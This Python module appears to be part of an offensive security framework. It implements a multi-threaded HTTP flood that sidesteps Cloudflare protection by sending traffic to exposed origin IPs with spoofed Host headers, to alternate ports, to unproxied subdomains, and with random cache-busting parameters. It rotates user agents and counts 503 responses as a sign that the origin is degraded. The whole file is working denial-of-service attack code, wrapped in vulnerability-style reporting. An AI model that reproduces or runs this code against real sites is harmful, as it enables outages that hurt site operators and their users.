import http.client, random, socket, ssl, threading, time, uuid
from urllib.parse import urlparse
from core.colors import Colors
from modules.user_agents import random_ua

class CFBypass:
    def __init__(self, engine, target, ctx):
        self.e, self.target, self.ctx = engine, target, ctx or {}
        p = urlparse(target if "://" in target else "https://" + target)
        self.host, self.path = p.hostname or target, p.path or "/"
        self.stop_event = threading.Event(); self.lock = threading.Lock()
        self.counts = {"200":0,"403":0,"429":0,"503":0,"err":0}
    def run(self):
        vecs = []
        if self.ctx.get("origin_ips"): vecs += ["direct-origin","alt-port"]
        if self.ctx.get("gray_cloud_subs"): vecs.append("gray-cloud")
        vecs.append("cache-bypass")
        n = int(self.ctx.get("threads", 100)) // max(1, len(vecs))
        Colors.info(f"CF bypass flood — vectors={vecs} threads/vec={n} — Ctrl+C to stop")
        ws = []
        for v in vecs:
            for _ in range(max(1, n)):
                ws.append(threading.Thread(target=self._w, args=(v,), daemon=True)); ws[-1].start()
        try:
            while any(w.is_alive() for w in ws): time.sleep(0.5)
        except KeyboardInterrupt:
            print(); Colors.info("stopping CF bypass")
        finally:
            self.stop_event.set(); [w.join(timeout=2) for w in ws]
        Colors.info(f"done — 200:{self.counts['200']} 403:{self.counts['403']} 429:{self.counts['429']} 503:{self.counts['503']} err:{self.counts['err']}")
        self.e.extra_blocks["cf_bypass"] = {"target": self.target, "vectors": vecs, "counts": self.counts, "origin_ips": self.ctx.get("origin_ips", []), "gray_cloud_subs": self.ctx.get("gray_cloud_subs", [])}
        if self.ctx.get("origin_ips"):
            self.e.find(title=f"Origin IP exposed: {', '.join(self.ctx['origin_ips'][:3])}", severity="high", module="cf_bypass", target=self.target, description="Direct-origin flood reached origin")
        if self.counts["503"]:
            self.e.find(title="Origin degraded under CF bypass", severity="high", module="cf_bypass", target=self.target, description=f"503 count {self.counts['503']}")
    def _w(self, vector):
        while not self.stop_event.is_set():
            c = None
            try:
                if vector == "direct-origin" and self.ctx.get("origin_ips"):
                    ip = random.choice(self.ctx["origin_ips"])
                    c = http.client.HTTPConnection(ip, 80, timeout=5)
                    c.putrequest("GET", self.path, skip_host=True); c.putheader("Host", self.host)
                elif vector == "alt-port" and self.ctx.get("origin_ips"):
                    ip = random.choice(self.ctx["origin_ips"]); port = random.choice(self.ctx.get("alt_ports") or [8443,2053,2083,8080])
                    c = http.client.HTTPConnection(ip, port, timeout=5)
                    c.putrequest("GET", self.path, skip_host=True); c.putheader("Host", self.host)
                elif vector == "gray-cloud" and self.ctx.get("gray_cloud_subs"):
                    sub = random.choice(self.ctx["gray_cloud_subs"])
                    c = http.client.HTTPConnection(sub, 80, timeout=5)
                else:
                    ctxs = ssl.create_default_context(); ctxs.check_hostname = False; ctxs.verify_mode = ssl.CERT_NONE
                    c = http.client.HTTPSConnection(self.host, 443, timeout=5, context=ctxs)
                    sep = "&" if "?" in self.path else "?"
                    self.path_override = f"{self.path}{sep}_cb={uuid.uuid4().hex[:10]}"
                hdrs = {"User-Agent": random_ua(), "Cache-Control": "no-cache, no-store", "Pragma": "no-cache"}
                if vector != "cache-bypass":
                    c.putheader("User-Agent", hdrs["User-Agent"]); c.putheader("Connection","keep-alive"); c.endheaders()
                else:
                    c.request("GET", self.path_override, headers=hdrs)
                r = c.getresponse(); r.read(256)
                k = str(r.status) if str(r.status) in ("200","403","429","503") else None
                if k:
                    with self.lock: self.counts[k] += 1
            except Exception:
                with self.lock: self.counts["err"] += 1
            finally:
                if c:
                    try: c.close()
                    except Exception: pass
def run(engine, target, ctx):
    CFBypass(engine, target, ctx).run()
